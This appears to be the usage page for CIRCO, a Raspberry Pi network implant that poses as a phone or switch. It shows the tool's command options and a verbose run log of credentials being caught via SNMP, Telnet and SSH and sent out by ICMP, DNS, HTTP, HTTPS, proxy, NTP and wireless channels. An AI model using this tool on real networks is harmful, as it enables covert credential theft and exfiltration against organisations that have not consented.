# CIRCO Usage
***
## Help

```
pi@circo-box:/home/pi-enc/circo/circo $ sudo ./circo.py
  ____ ___ ____   ____ ___
 / ___|_ _|  _ \ / ___/ _ \
| |    | || |_) | |  | | | |
| |___ | ||  _ <| |__| |_| |
 \____|___|_| \_\\____\___/


Author: Emilio / @ekio_jp
Version: 1.5

usage: circo.py [-h] [-v] (-i <eth0> | -b) [-A] [-p] [-t] [-d] [-w] [-s] [-x]
                [-n] [-a <wlan1>]

optional arguments:
  -h, --help     show this help message and exit
  -v, --verbose  Enable debugging
  -i <eth0>      Single Mode: <eth0>
  -b, --bridge   Bridge Mode: Use eth0 & eth1
  -A, --ALL      All exfiltration except wifi
  -p, --ping     PING exfiltration
  -t, --trace    Traceroute exfiltration
  -d, --dns      DNS exfiltration
  -w, --web      HTTP exfiltration
  -s, --ssl      HTTPS exfiltration
  -x, --prx      Proxy exfiltration
  -n, --ntp      NTP exfiltration
  -a <wlan1>     Wireles exfiltration
pi@circo-box:/home/pi-enc/circo/circo $
```

Using `-v` will print out the program flow and also when credentials been sent
out
The `-i eth0` (single mode) or `-b` (bridge mode) are mandatory, we need a LAN NIC to be a Phone/Switch (single mode) or 2 LAN NIC (eth0 to switch) and (eth1 to phone).
Extraction modes are optional, you can combine 1 or all in any order
Note `-a wlan1` need a wireless NIC adaptor *capable* of packet injection, I
found using the onbord Raspberry PI wireless is unstable so I opt for a USB
wireless dongle (RT3080/RT3070) work out-of-the-box with Raspbian

## Running Examples

# Using bridge mode (-b) ALL (-A) exfiltration methods and verbose mode (-v)

```
pi@circo-box:/home/pi-enc/circo/circo $ sudo ./circo.py -v -b -A
  ____ ___ ____   ____ ___
 / ___|_ _|  _ \ / ___/ _ \
| |    | || |_) | |  | | | |
| |___ | ||  _ <| |__| |_| |
 \____|___|_| \_\\____\___/


Author: Emilio / @ekio_jp
Version: 1.5

MAC change started - switch
MAC change ended - switch
CDP/LLDP discover started
CDP/LLDP discover ended
DHCP started
DHCP ended
Interface config started
Interface config ended
ARP gw started
ARP gw ended
Proxy Discovery started
Found DHCP option 252: http://10.10.10.1:88/proxy.pac
Proxy Discovery ended
Hostname setup - switch
CDPd started - switch
LLDP started - switch
SNMP config created
NMAP fooler started
SNMP catcher started
Telnet Grab started
Telnet Grab ended
CLI config created
TELNET catcher started
SSH catcher started
Case alarm started
Credentials by line 300sec interval (20s verbose)
Sending credentials via ICMP
Sending credentials via Traceroute
Sending credentials via DNS
Sending credentials via HTTP
Sending credentials via HTTPS
Found SNMP credentials
Sending credentials via Proxy: 10.10.10.1:8080
Sending credentials via NTP
Sending credentials via ICMP
Sending credentials via Traceroute
Sending credentials via DNS
Sending credentials via HTTP
Sending credentials via HTTPS
Sending credentials via Proxy: 10.10.10.1:8080
Sending credentials via NTP
Sending credentials via ICMP
Sending credentials via Traceroute
Sending credentials via DNS
Sending credentials via HTTP
Sending credentials via HTTPS
Sending credentials via Proxy: 10.10.10.1:8080
Sending credentials via NTP
Credentials by line 300sec interval (20s verbose)
^C
pi@circo-box:/home/pi-enc/circo/circo $
```